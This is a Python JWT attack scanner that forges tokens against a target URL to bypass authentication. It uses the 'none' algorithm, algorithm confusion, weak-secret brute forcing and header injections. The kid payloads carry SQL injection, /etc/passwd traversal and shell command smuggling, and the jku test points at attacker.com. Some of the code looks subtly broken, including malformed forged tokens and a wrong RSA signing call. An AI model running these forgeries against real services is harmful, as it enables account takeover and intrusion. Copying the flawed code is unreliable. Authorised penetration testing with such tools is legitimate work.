import requests
import json
import base64
import hmac
import hashlib
import re
from urllib.parse import urljoin, urlparse
from utils.helpers import VulnSeverity


class JWTScanner:
    def __init__(self, target_url: str, timeout: int = 15):
        self.target_url = target_url
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        })
        self.jwks_endpoints = [
            '/.well-known/jwks.json',
            '/jwks.json',
            '/api/jwks',
            '/.well-known/openid-configuration',
            '/.well-known/oauth-authorization-server',
        ]
        self.common_secrets = ['secret', 'password', 'changeme', 'test', '12345', 'jwt_secret', 'key', '123456', 'pass', 'secret123']
        self.jwt_re = re.compile(r'(eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+)')
        self.fragment_re = re.compile(r'(eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+)', re.IGNORECASE)

    def _add_finding(self, findings, **kwargs):
        findings.append(kwargs)

    def _b64decode(self, data):
        try:
            padded = data + '=' * (4 - len(data) % 4) if len(data) % 4 else data
            return base64.urlsafe_b64decode(padded).decode('utf-8', errors='ignore')
        except:
            return None

    def _b64encode(self, data):
        return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

    def _extract_jwks(self):
        result = {'keys': None, 'found': False}
        for ep in self.jwks_endpoints:
            url = urljoin(self.target_url, ep)
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    try:
                        data = resp.json()
                        if 'keys' in data:
                            result['keys'] = data['keys']
                            result['found'] = True
                            result['url'] = url
                            break
                        if 'jwks_uri' in data:
                            jwks_url = urljoin(self.target_url, data['jwks_uri'])
                            resp2 = self.session.get(jwks_url, timeout=self.timeout, verify=False)
                            if resp2.status_code == 200:
                                data2 = resp2.json()
                                if 'keys' in data2:
                                    result['keys'] = data2['keys']
                                    result['found'] = True
                                    result['url'] = jwks_url
                                    break
                    except:
                        pass
            except:
                continue
        return result

    def _extract_jwt_tokens(self):
        tokens = []
        parsed = urlparse(self.target_url)
        base = f'{parsed.scheme}://{parsed.netloc}'
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            body = resp.text
            for match in self.jwt_re.finditer(body):
                tokens.append(match.group(1))
            for match in self.fragment_re.finditer(body):
                t = match.group(1)
                if t not in tokens:
                    tokens.append(t)
            auth_header = resp.headers.get('Authorization', '')
            if auth_header.startswith('Bearer '):
                tok = auth_header[7:]
                if tok not in tokens:
                    tokens.append(tok)
            for cookie in self.session.cookies:
                cval = cookie.value
                if self.jwt_re.match(cval):
                    if cval not in tokens:
                        tokens.append(cval)
        except:
            pass
        try:
            resp_well = self.session.get(urljoin(self.target_url, '/.well-known/jwks.json'), timeout=5, verify=False)
        except:
            pass
        try:
            resp = self.session.post(self.target_url, data={'token': 'test'}, timeout=self.timeout, verify=False)
            body = resp.text
            for match in self.jwt_re.finditer(body):
                t = match.group(1)
                if t not in tokens:
                    tokens.append(t)
        except:
            pass
        return list(set(tokens))

    def _decode_jwt(self, token):
        try:
            parts = token.split('.')
            if len(parts) != 3:
                return None, None, None
            header = self._b64decode(parts[0])
            payload = self._b64decode(parts[1])
            if header and payload:
                return json.loads(header), json.loads(payload), parts[2]
            return None, None, None
        except:
            return None, None, None

    def _make_token(self, header, payload, signature=''):
        def b64_encode(obj):
            return self._b64encode(json.dumps(obj).encode())
        h = b64_encode(header)
        p = b64_encode(payload)
        return f'{h}.{p}.{signature}'

    def _try_token(self, token):
        try:
            resp = self.session.get(self.target_url,
                headers={'Authorization': f'Bearer {token}'},
                timeout=self.timeout, verify=False)
            return resp
        except:
            return None

    def _test_algorithm_confusion(self, findings, token, header, payload, jwks_info):
        if jwks_info.get('found') and jwks_info.get('keys'):
            pub_key = None
            for key in jwks_info['keys']:
                if key.get('kty') == 'RSA' and key.get('n') and key.get('e'):
                    try:
                        from cryptography.hazmat.primitives.asymmetric import rsa
                        from cryptography.hazmat.primitives import serialization
                        import base64 as b64
                        n_bytes = b64.urlsafe_b64decode(key['n'] + '==')
                        e_bytes = b64.urlsafe_b64decode(key['e'] + '==')
                        n_int = int.from_bytes(n_bytes, 'big')
                        e_int = int.from_bytes(e_bytes, 'big')
                        pub_key = rsa.RSAPublicNumbers(e_int, n_int).public_key()
                        pub_key_pem = pub_key.public_bytes(
                            encoding=serialization.Encoding.PEM,
                            format=serialization.PublicFormat.SubjectPublicKeyInfo
                        )
                    except:
                        pass
                    if pub_key:
                        break
            if pub_key:
                new_header = {'alg': 'HS256', 'typ': 'JWT'}
                new_payload = payload.copy()
                token_data = self._make_token(new_header, new_payload, '')
                sig = hmac.new(pub_key_pem, token_data.encode(), hashlib.sha256).digest()
                sig_b64 = self._b64encode(sig)
                forged = f'{token_data}.{sig_b64}'
                try:
                    resp = self._try_token(forged)
                    if resp and resp.status_code == 200:
                        self._add_finding(findings,
                            type='JWT Algorithm Confusion',
                            severity=VulnSeverity.CRITICAL,
                            url=self.target_url,
                            description='JWT algorithm confusion: RS256 public key used as HMAC secret (HS256)',
                            evidence=f'Forged HS256 JWT signed with extracted RSA public key from {jwks_info["url"]}. Server accepted the modified token.',
                            methodology_tags=['JWT', 'algorithm-confusion', 'HS256', 'RS256'])
                except:
                    pass

    def _test_none_algorithm(self, findings, token, header, payload):
        for none_style in ['none', 'None', 'NONE', 'nOnE']:
            for variations in [
                {'alg': none_style},
                {'alg': none_style, 'typ': 'JWT'},
            ]:
                forged = self._make_token(variations, payload, '')
                try:
                    resp = self._try_token(forged)
                    if resp and resp.status_code == 200:
                        self._add_finding(findings,
                            type='JWT None Algorithm',
                            severity=VulnSeverity.CRITICAL,
                            url=self.target_url,
                            description='JWT "none" algorithm accepted by server',
                            evidence=f'JWT with alg={none_style} and empty signature was accepted. Status: {resp.status_code}.',
                            methodology_tags=['JWT', 'none-algorithm', 'signature-bypass'])
                        return
                except:
                    continue

    def _test_kid_injection(self, findings, token, header, payload):
        kid_payloads = [
            {'kid': "' UNION SELECT 'a','b'-- -"},
            {'kid': '/dev/null'},
            {'kid': '/etc/passwd'},
            {'kid': '../../../../../../dev/null'},
            {'kid': '|echo INJECTED'},
            {'kid': '; echo INJECTED'},
        ]
        for kid in kid_payloads:
            try:
                new_header = {**header, **kid}
                forged = self._make_token(new_header, payload, token.split('.')[2])
                resp = self._try_token(forged)
                if resp and resp.status_code == 200:
                    self._add_finding(findings,
                        type='JWT Kid Injection',
                        severity=VulnSeverity.HIGH,
                        url=self.target_url,
                        description=f'JWT "kid" header injection: {kid["kid"]}',
                        evidence=f'Server accepted JWT with kid="{kid["kid"]}". Possible SQLi or path traversal via kid.',
                        methodology_tags=['JWT', 'kid-injection', 'SQLi', 'path-traversal'])
                    break
            except:
                continue

    def _test_jku_injection(self, findings, token, header, payload):
        attacker_jwks = 'https://attacker.com/jwks.json'
        try:
            new_header = {**header, 'jku': attacker_jwks}
            forged = self._make_token(new_header, payload, token.split('.')[2])
            resp = self._try_token(forged)
            if resp and resp.status_code == 200:
                self._add_finding(findings,
                    type='JWT JKU Header Injection',
                    severity=VulnSeverity.CRITICAL,
                    url=self.target_url,
                    description='JWT "jku" header injection pointing to attacker-controlled JWKS',
                    evidence=f'Server accepted token with jku={attacker_jwks}. Attacker can host arbitrary JWKS keys.',
                    methodology_tags=['JWT', 'jku-injection', 'JWKS', 'SSRF'])
        except:
            pass

    def _test_jwk_injection(self, findings, token, header, payload):
        try:
            from cryptography.hazmat.primitives.asymmetric import rsa
            from cryptography.hazmat.primitives import serialization
            import base64 as b64
            priv_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
            pub_key = priv_key.public_key()
            pub_nums = pub_key.public_numbers()
            n_bytes = pub_nums.n.to_bytes((pub_nums.n.bit_length() + 7) // 8, 'big')
            e_bytes = pub_nums.e.to_bytes((pub_nums.e.bit_length() + 7) // 8, 'big')
            n_b64 = b64.urlsafe_b64encode(n_bytes).rstrip(b'=').decode()
            e_b64 = b64.urlsafe_b64encode(e_bytes).rstrip(b'=').decode()
            jwk = {'kty': 'RSA', 'n': n_b64, 'e': e_b64, 'alg': 'RS256'}
            new_header = {**header, 'jwk': jwk, 'alg': 'RS256'}
            import json as _json
            h_b64 = self._b64encode(_json.dumps(new_header).encode())
            p_b64 = token.split('.')[1]
            data = f'{h_b64}.{p_b64}'.encode()
            sig = priv_key.sign(data, hashlib.sha256)
            sig_b64 = self._b64encode(sig)
            forged = f'{h_b64}.{p_b64}.{sig_b64}'
            resp = self._try_token(forged)
            if resp and resp.status_code == 200:
                self._add_finding(findings,
                    type='JWT JWK Header Injection',
                    severity=VulnSeverity.CRITICAL,
                    url=self.target_url,
                    description='JWT "jwk" header injection: attacker embedded own RSA public key in token header',
                    evidence='Server accepted token signed with attacker-generated RSA key pair via embedded JWK.',
                    methodology_tags=['JWT', 'jwk-injection', 'embedded-key', 'signature-bypass'])
        except:
            pass

    def _test_weak_hmac_secret(self, findings, token, header, payload):
        if header.get('alg') not in ('HS256', 'HS384', 'HS512', 'HS256', 'HS256'):
            return
        data = f'{token.split(".")[0]}.{token.split(".")[1]}'.encode()
        for secret in self.common_secrets:
            try:
                sig = hmac.new(secret.encode(), data, hashlib.sha256).digest()
                sig_b64 = self._b64encode(sig)
                forged = f'{data.decode()}.{sig_b64}'
                resp = self._try_token(forged)
                if resp and resp.status_code == 200:
                    self._add_finding(findings,
                        type='JWT Weak HMAC Secret',
                        severity=VulnSeverity.CRITICAL,
                        url=self.target_url,
                        description=f'JWT weak HMAC secret brute-forced: "{secret}"',
                        evidence=f'Server accepted token signed with common HMAC secret "{secret}". Signature verification bypassed.',
                        methodology_tags=['JWT', 'weak-secret', 'HMAC', 'brute-force'])
                    return
            except:
                continue

    def _test_known_secrets(self, findings, token, header, payload):
        for secret in self.common_secrets:
            try:
                data = f'{token.split(".")[0]}.{token.split(".")[1]}'.encode()
                sig = hmac.new(secret.encode(), data, hashlib.sha256).digest()
                sig_b64 = self._b64encode(sig)
                forged = f'{data.decode()}.{sig_b64}'
                for ep in ['/api/verify', '/api/validate', '/api/token']:
                    try:
                        url = urljoin(self.target_url, ep)
                        resp = self.session.post(url,
                            json={'token': forged},
                            timeout=self.timeout, verify=False)
                        if resp.status_code == 200:
                            self._add_finding(findings,
                                type='JWT Weak HMAC Secret (Known)',
                                severity=VulnSeverity.CRITICAL,
                                url=url,
                                description=f'JWT signed with known weak secret "{secret}" on token validation endpoint',
                                evidence=f'Token accepted by {ep} with secret="{secret}"',
                                methodology_tags=['JWT', 'weak-secret', 'known-secret', 'validation'])
                            return
                    except:
                        continue
            except:
                continue

    def scan(self):
        all_findings = []
        jwks_info = self._extract_jwks()
        tokens = self._extract_jwt_tokens()
        for token in tokens:
            header, payload, sig = self._decode_jwt(token)
            if not header or not payload:
                continue
            self._test_none_algorithm(all_findings, token, header, payload)
            self._test_kid_injection(all_findings, token, header, payload)
            self._test_jku_injection(all_findings, token, header, payload)
            self._test_weak_hmac_secret(all_findings, token, header, payload)
            self._test_known_secrets(all_findings, token, header, payload)
            self._test_algorithm_confusion(all_findings, token, header, payload, jwks_info)
            self._test_jwk_injection(all_findings, token, header, payload)
        if not tokens:
            common_params = ['token', 'jwt', 'access_token', 'api_key', 'auth', 'authorization']
            parsed = urlparse(self.target_url)
            base = f'{parsed.scheme}://{parsed.netloc}'
            for param in common_params:
                try:
                    test_url = f'{base}?{param}=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ0ZXN0IjoidGVzdCJ9.'
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if resp.status_code != 404:
                        all_findings.append({
                            'type': 'JWT Endpoint Discovery',
                            'severity': VulnSeverity.INFO,
                            'url': test_url,
                            'description': f'Parameter "{param}" may accept JWT tokens',
                            'evidence': f'Server returned {resp.status_code} when JWT was passed as {param}',
                            'methodology_tags': ['JWT', 'discovery', 'parameter-scan']
                        })
                except:
                    continue
        return all_findings
